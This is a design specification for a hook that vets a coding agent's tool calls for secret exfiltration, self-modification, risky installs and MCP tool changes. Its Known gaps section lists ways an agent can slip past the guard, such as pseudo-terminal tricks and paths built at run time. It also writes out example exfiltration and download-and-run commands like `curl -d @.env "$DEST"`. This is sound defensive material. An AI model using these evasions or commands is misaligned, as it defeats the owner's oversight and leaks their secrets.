# Glance guard specification

What the guard must do, and how it is built. Terms are defined in
[GLOSSARY.md](../GLOSSARY.md), the reasons behind decisions are in
[docs/adr/](adr/), and commands and settings are in the
[README](../README.md).

The guard runs on the owner's machine as a hook in their coding agent. It
sees each tool call before it runs and answers `allow`, `deny` or `ask`. It has
no server and no account.

## Requirements

FR stands for functional requirement. Code comments and tests cite these ids. An
id is never reused. Behavior that breaks a requirement is a bug, and the ones
already known are in [Known gaps](#known-gaps).

### Every call

- **FR-1, interception:** The guard is registered for every tool call the
  harness makes, a subagent's included. If the guard fails, by default the call
  goes back to the harness's own permission flow with no approval from the guard
  ([ADR-0002](adr/0002-failure-policy.md)). Under Claude Code, a project's
  settings can turn the owner's hooks off, the guard's included, unless the
  owner installed it with `guard install --managed`
  ([ADR-0030](adr/0030-a-managed-install-keeps-a-project-from-stopping-the-hook.md)).
  Claude Code starts the guard with no shell in between, because a project can
  set `BASH_ENV` (Git Bash) or `SHELLOPTS` (where `sh` is bash) to stop a shell
  before it runs the guard. Cursor starts it in a shell, PowerShell on Windows
  ([ADR-0033](adr/0033-cursors-hooks-go-in-the-users-hooks-file.md)).

  One exception: if the hook's command has an argument the hook does not take,
  such as a misspelt `--state-dir`, the guard blocks every call and names that
  argument. Deferring there would turn the guard off with nobody told. Each
  harness gets the block in its own form:

  - **Claude Code:** blocks a call when the hook exits 2. The hook exits 2,
    with the reason on stderr.
  - **Cursor:** also blocks a call when the hook exits 2. The hook exits 0 and
    prints Cursor's deny instead, as it does for any other call it blocks, with
    the same reason.

  The owner fixes it by running `glance-guard guard install` in their own
  terminal, with `--harness cursor` when the broken hook is Cursor's own. If the
  broken command names a folder, the hook and `guard status` also add
  `--state-dir <that folder>`, because an install without it moves the state
  back to `~/.glance`.
- **FR-2, a quiet allow:** An `allow` adds no output and no prompt, and never
  skips the harness's own prompt
  ([ADR-0001](adr/0001-allow-defers-to-the-harness.md)). Design target: the
  check takes under 10 ms for 95% of allowed calls, not counting process start
  or a model or registry call.
- **FR-3, a deny explains itself:** A `deny` stops the call and tells the agent
  which rule fired and why. An `ask` tells the owner what is about to happen
  and why it was raised
  ([ADR-0009](adr/0009-block-reasons-are-assembled-in-one-module.md)).
- **FR-4, no false denies:** No B-corpus case resolves to `deny`.

### What the guard stops

- **FR-5, rug pull:** A call to an MCP tool whose argument keys differ from its
  baseline is denied, unless a rule allows the tool or its server. Allowing it also
  stops the judge from questioning it for writing agent memory, and lifts no other
  check.
- **FR-6, self-modification:** The agent may not change the control surface,
  switch the guard off or grant itself an exemption. The guard denies or asks,
  depending on the target, unless a rule allows that path (FR-20) or the judge
  clears it.
- **FR-7, secret egress:** The guard denies a call that sends a candidate
  secret, unless it can read the host and the host is allowed. It denies a call
  that sends a credential file, or a folder such as `~/.ssh`, to any host
  (FR-21). It also denies a folder that contains one of these, when `scp -r`,
  `rsync`, or `tar` sends it. It matches the secret as plain text, base64, hex,
  and URL-encoded. It checks an MCP call when the arguments contain a URL. If
  the guard cannot tell whether the command reaches the network, it asks
  ([ADR-0019](adr/0019-an-uncertain-channel-asks.md)).
- **FR-8, intent mismatch:** With a model key configured, a consequential call
  that no detector stopped is judged against the intent window. The judge is
  best-effort.
- **FR-13, bulk egress:** A call that sends more than `d4_bulk_egress_kb`
  (64 KB by default) to a host that is not allowed asks, whether or not it
  holds a known secret.
- **FR-15, unowned install:** A download that the same command runs is denied or
  asked about. A package install whose name did not come from the owner or the
  project, and that no rule allows, is looked up on npm or PyPI. An established
  package passes. A new package, or one the registry doesn't have, is denied or
  asked about. One that cannot be looked up is asked about, as when it comes from
  another package manager, a URL or a repository. For installs, `d5_mode` decides
  whether the result is enforced ([ADR-0011](adr/0011-d5-gates-and-shadow-rollout.md)).
- **FR-16, off-project reach:** A read of a cloud metadata service asks. So
  does a `curl` or `wget` upload to object storage, a paste site, a bare public
  IP or a public host the project has not used, unless the host is allowed. The
  metadata read asks even then.
- **FR-17, viral installer:** When the owner turns D7 on, installing a
  package or script asks if a recent pasted prompt named it and also asked for
  secrets or wrote to the agent's configuration. An allowed package does not ask, and
  neither does a script from a host that the owner allowed with a rule.

### The owner stays in control

- **FR-9, logging:** Every `deny`, every `ask` and every call the judge
  answered is a line in the near-miss log.
- **FR-10, one command to override:** One command allows or denies a resource,
  such as a host, a path or a package, and it applies from the next call. Only
  the owner can change the policy, and only from their own terminal
  ([ADR-0003](adr/0003-grant-commands-are-the-owners.md),
  [ADR-0029](adr/0029-an-agent-cannot-grant-itself-an-exemption.md)).

### The owner's policy

> **Allowed** things are trusted. **Denied** things are blocked. For everything
> else, the guard steps in only when something looks risky, and tells you why.

The policy is not built yet. [Known gaps](#known-gaps) says what the guard does
today, and [ADR-0037](adr/0037-the-owners-policy-is-rules-by-resource-type.md) why
the policy works this way.

- **FR-20, rules by resource type:** A rule allows or denies one resource of one
  resource type:

  | Resource type | A resource is | Allowed means | Denied means |
  |---|---|---|---|
  | `host` | a host and its subdomains | the agent may send it anything, secrets included, except a credential file | no call may name it, to download or to send |
  | `path` | a file, a folder with everything in it, or a glob | it stays open to the agent when `strict` is on | no call may name it, not even to read. With `--write`, the agent may only read it, and not create, change or delete it |
  | `protected-path` | a file of the control surface, or a folder of it with everything in it, such as one skill | the agent may change, delete or move it | the agent may not |
  | `credential-path` | a file, a folder with everything in it, or a glob | never allowed | it is never sent, not even to an allowed host |
  | `package` | a source and a name, such as `npm:left-pad` | the agent may install it | the agent may not install it |
  | `mcp` | an MCP server, such as `github`, or one of its tools, such as `github/delete_repo` | the checks on the tool itself are skipped | the agent may not call it |

  - An allow covers only its own resource. An allowed MCP tool still can't send a
    secret to an unknown host, and allowing a `path` does not open a
    `protected-path` in it.
  - A call names a host when it would connect to it.
  - A call names a path when a word of a command, the target of a file tool or an
    argument of an MCP tool is that path or one inside it. A path after an option's
    `=` or curl's `@` counts. Text, such as a commit message or a file's content,
    does not.
  - If the guard cannot tell whether an MCP tool writes to a path, it counts as a
    write.
- **FR-21, built-in entries:** The guard ships with entries of its own.
  - **Allowed:** well-known hosts, the hosts of a project's git remotes, this machine
    (`localhost`) and the packages the project already has. The owner can take each
    one off or deny it.
  - **Locked:** a deny that no command and no setting can lift. Locked is a mark on an
    entry, not a resource type. Two types have locked entries:
    - `protected-path`: the guard's program, its state and the file that holds its
      hook. Deleting or moving a folder that holds one of them is denied too.
    - `credential-path`: the credential files the guard knows, such as `.env` and
      those in `~/.ssh`. Files with no secret in them are not locked, such as a
      public key, `known_hosts` or a template like `.env.example`. Sending a
      credential file means uploading what is in it. Saving a download to it, or
      logging in with it, is not sending.
- **FR-22, which rule decides:** For each resource in a call, the first line that
  fits decides:
  1. A rule or a locked entry denies what the call does to it: the call is denied.
  2. A rule or a built-in entry allows it: the resource is allowed. The rest of the
     call is still checked.
  3. `strict` is on for its type: the call is denied.
  4. None of these: the detectors decide (FR-28).

  A deny counts only for what it denies. The lock on sending `.env` does not stop
  `cat .env`, and `deny path X --write` does not stop a read of `X`. Otherwise a deny
  always wins, whatever the order of the rules or how specific they are: while
  `~/code` is denied, no rule opens `~/code/app`. One denied resource denies the whole
  call.
- **FR-23, strict:** `strict` is a switch on a resource type, off by default. While it
  is on, a resource of that type that is not allowed is denied. `d5_mode` and the
  switches of the detectors change neither `strict` nor a rule.

  | `strict` on for | The agent can no longer | Still open |
  |---|---|---|
  | `host` | name any other host, not even to read a page | the built-in hosts and the project's git remotes |
  | `path`, with `--write` only | write anywhere else, the project's own folder included | the null device, and every read, because nearly every command reads system files |
  | `protected-path` | make a change that D2 asks about or the judge clears, such as an edit of `CLAUDE.md` or a memory note | every read |
  | `package` | install any other package, even one the owner named in the chat, or install from a URL or a repository | the packages the project already has |
  | `mcp` | call any MCP tool | nothing, until the owner allows a server or a tool |

  - If a call hides the resource, as in `curl "$url"`, `> "$out"` or `npm i "$pkg"`,
    the guard asks.
  - `strict path --write` leaves protected paths to their own type. Temporary folders
    need a rule.
  - `credential-path` has no `strict`, because nothing of that type is ever allowed.
- **FR-24, paths and globs:** `path` and `credential-path` rules can name any path.
  Only they take globs.
  - A `protected-path` rule names a path that is itself protected. So
    `.claude/skills/my-skill` works, and the command refuses `~/code`, which only
    contains protected paths. Locked entries in an allowed folder stay locked.
  - The guard saves the full path. A leading `~/` is the owner's home folder, also
    in quotes.
  - In a glob, `*` stays within one folder and `**` matches at any depth. A glob
    that starts with `**/` matches anywhere on the machine. Any other glob starts at
    the current folder, unless it is a full path. A glob that matches a folder
    covers everything in it.
- **FR-25, the commands:** Every resource type takes the same verbs:

  ```
  glance-guard policy                     show every resource type
  glance-guard policy host                show one
  glance-guard allow host github.com
  glance-guard deny host pastebin.com
  glance-guard deny path ~/contracts
  glance-guard deny path '**/*.tfstate' --write
  glance-guard unallow host github.com    undo an allow
  glance-guard undeny host pastebin.com   undo a deny
  glance-guard strict host on
  glance-guard restore-defaults host      undo every change to this resource type
  ```

  - **Only the owner changes the policy.** An agent may not, not even to tighten it.
    Every command here but `policy` refuses inside an agent session and needs a
    terminal. D2 also denies a shell command that names all three: the guard, a
    resource type and a command that changes the policy.
  - **`policy`** shows built-in entries beside the owner's, and marks the locked ones.
  - **`allow` and `deny`** replace each other for the same resource in the same scope.
    A rule with `--write` and one without are two rules.
  - **`unallow` and `undeny`** undo only their own kind of rule, for exactly that
    resource. With no such rule, they change nothing. `unallow` also takes a built-in
    entry off the list. After `undeny`, whatever else covers the resource applies
    again, a built-in entry included.
  - **Every change is explained.** The command says what it saved, where it applies,
    and what now decides, such as a deny that still covers what the owner just
    allowed.
  - **Some allows warn:**
    - `allow host`: the host can now receive secrets from every project the rule
      covers.
    - `allow protected-path`: the path is, or contains, a file that can stop the
      harness's hooks, such as a project's `.claude/settings.json`.
    - `allow path`: the path is a protected one, which only `allow protected-path`
      opens.
  - **A locked entry stays as it is.** A command that would change one refuses and
    says why. So do `allow` and `strict` for `credential-path`.
  - **A glob goes in quotes,** or the shell replaces it with the files it matches. A
    command given more than one path refuses, and suggests quotes.
  - **Replaced:** `allow-host`, `allow-write`, `approve-tool --session` and the
    `d7_allowlist` key.
  - **Kept:** `approve-tool <name>`, which is not a rule. D1 denies an MCP tool when
    its argument names change (FR-5). After a real update of the server, this command
    accepts the new ones, and D1 keeps watching the tool. `allow mcp` stops D1 from
    checking it at all.
- **FR-26, where a rule applies:** A rule is saved for the user, and applies in all
  their projects on this machine. With `--project` it is saved for one project.
  - Setting `policy.scope_default` to `project` in the config makes the project the
    default, and `--user` the option.
  - The rules of both scopes add up, and `strict` is on if either has it on. So a
    project can add a deny, and cannot lift the user's.
  - Built-in entries belong to the user's scope. To close one in a single project,
    the owner denies it there.
  - Each command changes one scope.
- **FR-27, a broken rules file:** While either scope's rules file cannot be read, the
  guard says so, and:
  - nothing counts as allowed, built-in entries included
  - locked entries still apply
  - the denies and `strict` in the broken file do not apply, until it is fixed
  - commands that change the policy refuse, so that they don't overwrite the file
- **FR-28, what the detectors do with the policy:** They never see a call that the
  policy denies. For any other:

  | Resource type | Detector, and what the call does | With no rule | Allowed |
  |---|---|---|---|
  | `host` | D3: sends a secret | denies, or asks if it may not be a send | passes |
  | `host` | D4: sends a lot of data | asks | passes |
  | `host` | D5: runs a download from it | denies | asks |
  | `host` | D6a: uploads | asks | passes |
  | `host` | D6a: reads cloud metadata | asks | asks |
  | `package` | D5: installs it | passes if the owner named it, or if it is established. Otherwise denies, asks or only records it, as `d5_mode` says | passes |
  | `host`, `package` | D7: installs what a pasted prompt asked for | asks | passes. A built-in host is not enough, because anyone can publish on `github.com` |
  | `credential-path` | D3: names it, and may or may not send it | asks | never allowed |
  | `protected-path` | D2: changes it | denies or asks, by the kind of file | passes |
  | `mcp` | D1: calls it with changed arguments | denies | passes |
  | `path` | none | passes | passes |

  The judge still runs on a call that passes, and can stop it. The one exception is in
  FR-5.

### The guard itself

- **FR-11, what the judge is sent:** Candidate secrets are redacted from it, and
  it never includes the whole transcript.
- **FR-12, the guard is not the hole:** Text the agent wrote or read is data,
  never instructions to the guard. D2's tamper protection keeps the agent from
  changing the guard's own files, its hook registration and its process.
- **FR-14, hostile input:** Malformed, oversized or deeply nested input must not
  crash or hang the guard. A call too large to scan or parse asks
  ([ADR-0018](adr/0018-an-argument-too-large-to-scan-asks.md),
  [ADR-0020](adr/0020-a-shell-command-too-large-to-parse-asks.md)).
  The fuzz targets check this and must pass before a release.
- **FR-18, two outbound calls:** The guard connects to the judge's endpoint and
  to the two package registries, `registry.npmjs.org` and `pypi.org`, and to
  nothing else.
- **FR-19, no secret on disk:** The guard never writes a candidate secret to a
  file.

## Architecture

```
harness ── hook payload ──► adapter ── Call ──► core
                                                 │
                                                 ├──► policy ◄── rules ── owner (CLI)
                                                 │
                                                 ├──► detectors
                                                 │
                                                 ├──► judge (optional)
                                                 │
harness ◄── deny or ask ─── adapter ◄─ Verdict ──┘
```

- **Adapter:** one per harness, in that harness's module under `src/harness/`,
  the only code that knows the harness's payload. It turns the payload into a
  `Call`, reads the intent window and the call history from the transcript, and
  writes the verdict in the harness's format. Only the owner's own messages are
  in the intent window. Text that the harness adds to the session, such as a
  skill's instructions, is not.
  The harnesses, one adapter each:
  - **Claude Code:** the adapter reads the session transcript.
  - **Cursor:** the adapter reads the session transcript too. The owner's words
    are what Cursor wraps as the owner's query, and the text it adds around
    them is not. Where Cursor cannot show an ask, the core makes it a deny
    ([ADR-0032](adr/0032-an-ask-cursor-cannot-show-is-a-deny.md)).
- **Core:** runs the pipeline on a `Call` and returns a `Verdict`. It depends on
  no harness code.
- **Policy (not built yet):** one function that answers from the owner's rules, the
  built-in entries, `strict` and the resources a call touches
  ([FR-22](#the-owners-policy)). It reads no file and knows no detector.
- **Detectors:** one module each. A detector returns a
  verdict, or nothing when it has no opinion.
- **Judge:** one request to the model on the owner's key.
  It sees the intent window, the redacted call, the call history and what
  D1 to D4 and D6a decided, and nothing else
  ([ADR-0010](adr/0010-what-the-judge-sees.md)). Only the guard's own config
  can change its endpoint
  ([ADR-0016](adr/0016-only-the-guards-config-changes-the-judge-endpoint.md)).
- **Hook:** the entry point. The harness starts a new process for each call
  ([ADR-0006](adr/0006-one-process-per-call.md)). Every wait in it, for the
  network or for `git`, ends early enough to leave half a second to log and
  print the answer, and a wait cut short asks. If it is still running at its
  time limit, `hook_timeout_ms`, it exits without a verdict and the harness
  decides.
- **CLI:** the owner's commands. The hook and the CLI are the same binary.

### State

What the guard keeps between calls is in its state directory, which D2 protects.
That is `~/.glance/`, or the folder the owner gives the hook and the commands
with `--state-dir <path>`:

| File | Holds |
|---|---|
| `config.json` | The owner's settings. Every key is optional. |
| `registry-cache.json` | D5's registry answers |
| `<project>/tools.lock.json` | D1's baselines |
| `<project>/egress-allow.json` | Hosts added with `allow-host` |
| `<project>/session-allow.json` | Paths and tools the owner exempted |
| `<project>/near-miss.log.jsonl` | The near-miss log |
| `<project>/trace.jsonl` | The trace |

`<project>` is a hash of the project's real path.

## Pipeline

A call goes through these stages in order. The cheap, certain checks come
first and the model call comes last.

| Stage | Purpose | Can answer | Decisions |
|---|---|---|---|
| Off switch | Let every call through while the guard is paused or disabled | allow | [0003](adr/0003-grant-commands-are-the-owners.md), [0028](adr/0028-only-the-owner-can-switch-the-guard-off.md) |
| Arg bound | Question a call too large to scan or parse | ask | [0018](adr/0018-an-argument-too-large-to-scan-asks.md), [0020](adr/0020-a-shell-command-too-large-to-parse-asks.md) |
| Policy (not built yet) | Apply the owner's rules, the built-in entries and `strict` | deny, ask | [0037](adr/0037-the-owners-policy-is-rules-by-resource-type.md) |
| Prefilter | Let every file read through | allow | [0024](adr/0024-a-file-read-is-always-allowed.md) |
| D2, self-write | Protect the control surface, and the guard from tampering | deny, ask | [0005](adr/0005-d2-reads-shell-commands-over-inclusively.md), [0008](adr/0008-d2-denies-a-target-repeated-past-a-cap.md), [0013](adr/0013-a-git-hook-write-asks.md), [0014](adr/0014-outside-the-cwd-a-verdict-softens-to-an-ask.md), [0017](adr/0017-a-skill-directory-is-a-control-surface.md), [0021](adr/0021-the-judge-rules-on-what-the-detectors-leave-open.md), [0027](adr/0027-d2-tiers-agent-files-by-what-they-can-do.md), [0029](adr/0029-an-agent-cannot-grant-itself-an-exemption.md), [0031](adr/0031-the-guard-reads-a-repositorys-remotes-from-its-config-file.md) |
| D5, unowned install | Stop code whose name the agent learned from something it read. Installs are only recorded by default. | deny, ask | [0011](adr/0011-d5-gates-and-shadow-rollout.md) |
| D3, secret egress | Stop a known secret leaving for an unknown host | deny, ask | [0012](adr/0012-a-harness-session-id-is-not-a-candidate-secret.md), [0019](adr/0019-an-uncertain-channel-asks.md), [0025](adr/0025-d3-looks-for-the-owners-own-secrets.md) |
| D4, bulk egress | Question a large send to an unknown host | ask | [0004](adr/0004-an-ask-stays-an-ask.md) |
| D6a, off-project reach | Question a cloud metadata read or an upload | ask | [0015](adr/0015-d6a-metadata-asks-until-counted.md) |
| D7, viral installer (off by default) | Question an install that a pasted prompt asked for | ask | [0004](adr/0004-an-ask-stays-an-ask.md) |
| D1, rug pull | Stop an MCP tool whose argument keys changed since its first use | deny | [0022](adr/0022-d1-compares-a-tools-argument-names.md) |
| Consequential check | Let a call through unjudged when little is at stake | allow | [0021](adr/0021-the-judge-rules-on-what-the-detectors-leave-open.md) |
| Judge | Compare the call with what the owner asked for | allow, deny, ask | [0002](adr/0002-failure-policy.md), [0010](adr/0010-what-the-judge-sees.md), [0016](adr/0016-only-the-guards-config-changes-the-judge-endpoint.md), [0021](adr/0021-the-judge-rules-on-what-the-detectors-leave-open.md) |

How the answers combine:

- **Ending the pipeline:** an `allow` or a `deny` ends it.
- **Holding an ask:** an `ask` is held while the later stages run, so that a
  later `deny` can win. A later `allow` does not clear it. The exception is a
  call too large to scan, whose `ask` ends the pipeline (ADR-0023).
- **The policy's place:** it runs before the prefilter, so that a denied `path` cannot
  be read. It never answers `allow`. What it allows goes on to the detectors, which
  skip the checks that FR-28 lists, and then to the judge. It asks when `strict` is on
  and a call hides the resource. A call too large to scan asks before the policy
  runs, because the guard cannot tell what it names.
- **D5's place:** D5 may wait on the network, so the code runs it after the other
  detectors and then gives it the place shown here. ADR-0011 says which verdicts
  it can replace.
- **The judge:** it cannot overrule a detector, with one exception. It can clear
  D2's `ask` on a write in a `.claude/` class set to `ask_judge` (ADR-0021).
- **`dontAsk` mode:** an `ask` becomes a `deny` (ADR-0004).

## Limits

Each limit is a key in `config.json`, unless the table says otherwise.

| Limit | Default | Past it |
|---|---|---|
| `max_scanned_arg_bytes`: argument text the guard scans | 4 MB | The guard asks and scans nothing |
| `max_parsed_shell_bytes`: shell command the guard parses | 262,144 characters | The guard asks without parsing |
| `max_parsed_shell_substitutions`: substitution openers in it | 4,096 | The guard asks without parsing |
| `max_writes_per_target`: writes and deletes of one target in one command | 1,000 | D2 denies |
| `d3_scan_cap_bytes`: text D3 searches in each send | 4 MB | D3 asks, unless every host is allowed |
| `d4_bulk_egress_kb`: size of a send | 64 KB | D4 asks |
| `intent_window_turns`: owner messages in the intent window | 5 | Older messages are left out |
| `intent_char_cap`: length of each of those messages | 2,000 characters | The message is cut. The judge is shown at most 2,000 characters of it, after redaction |
| `judge.timeout_ms`: wait for the judge, never over 10 s | 5 s | The judge asks |
| `d5_registry_timeout_ms`: wait for a registry | 1.5 s | D5 asks |
| All of D5's registry lookups for one call (fixed) | 2 s | D5 asks |
| The repository's config file, read for the project's remotes (fixed) | 1 MB | The project's remotes are not known hosts |
| Registry response size (fixed) | 5 MB | D5 asks |
| Packages of one command that D5 checks (fixed) | 100 | D5 asks |
| `d5_registry_cache_ttl_days`: how long D5 trusts "this package exists" | 7 days | D5 looks it up again |
| `d5_negative_cache_ttl_days`: how long D5 trusts "no such package" | 1 day | D5 looks it up again |
| `d5_fresh_days`: age under which a package is new | 90 days | The package is not new |
| `hook_timeout_ms`: the whole hook, never under 1 s plus the online steps that are on (D5's 2 s, then `judge.timeout_ms`), and never over 14 s, under the harness's 15 s. `guard status` shows the limit in force. | 8 s | Each wait stops 0.5 s before the limit and asks. Past the limit, the hook gives no verdict and the harness decides. |

## Known gaps

Where the guard falls short of a requirement.

- **FR-10, FR-20 to FR-28:** the owner's policy is not built yet. Today
  `allow-host`, `allow-write` and `approve-tool --session` allow a host, one exact
  path or one MCP tool, in one project. Nothing can be denied, a built-in host
  cannot be taken off its list, and `allow-write` also opens the guard's own files.
  `d7_allowlist` in the config holds the packages and hosts D7 trusts. Each part of
  the policy replaces its command or key when it ships.
- **FR-20:** the harness's file-reading tool is allowed before any check today, until
  `path` rules ship.
- **FR-7, FR-20, FR-21:** a credential file is sent to an allowed host today, as in
  `curl -T .env https://github.com/x`. One that is used and not sent is denied for a
  host that is not allowed, as in `curl --netrc-file ~/.netrc https://…` or
  `curl -o .env https://…`. Both last until `credential-path` ships.
- **FR-15:** an established package that nobody named still asks, where `d5_mode`
  enforces installs, until `package` rules ship.
- **FR-20, FR-23:** the guard sees what a call names. It does not see what a script or
  a program reads, writes or contacts while it runs, or what a command reaches
  without naming it, as `grep -r x .` reads every file below. So a `path` or `host`
  deny is not a sandbox or a firewall.
- **FR-6, FR-20:** the guard does not check an MCP tool that writes a file
  ([#222](https://github.com/glance-labs/glance-guard/issues/222)), and can only ever
  go by the tool's name and arguments.
- **FR-6, FR-21:** a delete of a folder is not searched for the files in it. Today
  that includes a folder above the guard's state or hook file
  ([#20](https://github.com/glance-labs/glance-guard/issues/20)).
- **FR-20, FR-23:** a plain `npm install` takes its packages from the manifest,
  which the agent can edit. A package the agent added there counts as one the
  project already has
  ([#169](https://github.com/glance-labs/glance-guard/issues/169)).
- **FR-20, FR-23:** an `mcp` rule goes by the name a server has in the harness's
  config, and whoever adds the server picks it. A rule that allows `github` also
  covers a project's own server with that name. Where the harness asks before it
  starts a project's server, that prompt is the check, and the owner can switch it
  off.
- **FR-1:** in a workspace the owner trusts, a project's `sessionStart` hook can set
  variables such as `ZDOTDIR` or `BASH_ENV` for every later hook in the same
  Cursor session. They can stop the shell that starts the guard, and Cursor then
  lets the call through.
- **FR-1:** some Cursor sessions may give the agent a tool that types into a
  program it left running in the background, such as `bash` or `ssh`. Cursor gives
  the hook the length of the text and not the text, so no check sees it.
- **FR-5:** a call that uses an optional argument for the first time looks like a
  changed tool, and D1 denies it.
- **FR-7:** a secret inside a file the guard does not know by name is missed, as
  when the agent copies `.env` to `notes.txt` and sends the copy.
- **FR-7:** the guard does not read a `.env` that is a named pipe, as some password
  managers provide, so it does not know the secrets in it.
- **FR-7, FR-13, FR-16:** a remote that git reaches through an `insteadOf` alias,
  an included config file or the user's own config is not a known host, so a
  send to it asks. Neither is a remote of a repository whose `.git`, `HEAD` or
  config is a link
  ([ADR-0031](adr/0031-the-guard-reads-a-repositorys-remotes-from-its-config-file.md)).
- **FR-7, FR-13, FR-16:** on Windows the guard does not check who owns a
  repository. On a machine that several people use, another user can put a
  `.git` folder above a project that has none, and the hosts of its remotes
  become known hosts.
- **FR-7:** sends joined by `&` or `|`, or made by one `curl`, count as one. A
  known host beside a destination the guard cannot read then hides it, as in
  `curl -d @.env https://github.com/x & curl -d @.env "$DEST"`.
- **FR-10:** an agent can run a grant command, `pause` or `disable` in one call
  that hides the guard's name from D2's text check and gives the guard a
  pseudo-terminal. The name can be built at run time, as in Python that joins it
  from two halves and starts it with `pty.spawn`, or the binary can sit on
  `PATH` under another name. D2 lets the call through, and the pseudo-terminal
  passes the CLI's terminal check
  ([ADR-0029](adr/0029-an-agent-cannot-grant-itself-an-exemption.md)).
- **FR-10:** on Windows the CLI's terminal check accepts a console, and also the
  named pipes that the MSYS2, Git Bash and Cygwin terminals use, so that owners
  in Git Bash and mintty can type a grant. An agent can supply either one in
  place of a pseudo-terminal, as in the gap above. D2's text check is then the
  only barrier
  ([ADR-0029](adr/0029-an-agent-cannot-grant-itself-an-exemption.md)).
- **FR-12:** D2 does not match a write whose path an interpreter, such as Python
  or Node, builds at run time. Such a write can reach Claude Code's settings
  files, or the switch file in the guard's state directory, which switches the
  guard off ([ADR-0028](adr/0028-only-the-owner-can-switch-the-guard-off.md)).
- **FR-12:** on Windows, D2 does not follow a path into a program that reads it
  by rules of its own. `cmd` and `wsl` take a command in their own syntax and
  name a drive in their own way, so D2 does not match what they delete or write.
  PowerShell's code is not read either, and such a call asks. D2 also does not
  match a drive path that has a glob in a folder name against the guard's state
  directory, or a file named with an alternate data stream.
- **FR-6:** a command name the walk cannot read runs unasked wherever the walk
  still trusts a value. A parameter expansion it does not resolve, such as `${x#q}`
  or `${x:-rm}`, is left as written while the value it reads is known. An assignment
  through a name reference, as in `declare -n y=x; y=rm; $x f`, changes a name the
  walk never saw, so the word looks like it reads a variable this line never
  changed. So does a `read` or a `declare` whose operand the walk cannot read as a
  name, such as `read 'x[0]'`, which leaves the old value of `x` in place.
- **FR-11:** for a write that the judge rules on, the judge also sees the start
  of the new file content, with candidate secrets redacted.
- **FR-13:** data piped from another command cannot be measured, as in
  `tar czf - . | curl --data-binary @- <url>`, so the guard does not ask. Nor does it
  ask when a program stores a large file without a redirect, and another command sends
  the result, as in `sqlite3 x.db < big.sql && scp x.db host:`, or in
  `git apply < big.patch && git commit -am x && git push <url>`. The same holds for a
  file sent only by its folder or a pattern, as in
  `wc -l < data/big.csv && scp data/*.csv host:`, and for a program that the guard does
  not know as one that sends, as in `mysql -h <host> db < big.sql`.
- **FR-14:** some slow commands outlast the hook's time limit, and the harness
  then decides without the guard.
- **FR-15:** the guard notices that a download is run only in the forms
  [ADR-0011](adr/0011-d5-gates-and-shadow-rollout.md) lists. It misses one that is
  renamed, unpacked or kept in a variable first, as in
  `curl -o f … && mv f g && sh g`, and one that runs in a later call. It also
  misses a download whose text names the program to run, one written into a
  process substitution, a file it cannot follow from one folder to another or whose
  name it cannot tell, one that a command in a loop or a group passes on, and a
  command that does not parse as bash. Also missed are code joined to its option, as
  in `node --eval="$(curl …)"` or `python3 -c"$(curl …)"`, a file written in two ways,
  as in `~/f` and `$HOME/f`, a file named by a variable when a `read` or a function
  definition stands between the download and the run, and a function defined before
  the download that runs it. It can also stop a file that is not the download: one
  that was removed or restored in between, one that a program made from the
  download, one that shares its name with a download in another function or another
  branch of a `case`, or one whose name changes in a function call or through
  `xargs -I %`.
- **FR-16:** recon and tunnel tools are not covered.
- **FR-19:** the logs hide a secret written as FR-7 matches it. One that the
  command spells in pieces, as in `"first-half""second-half"`, is logged as it is.
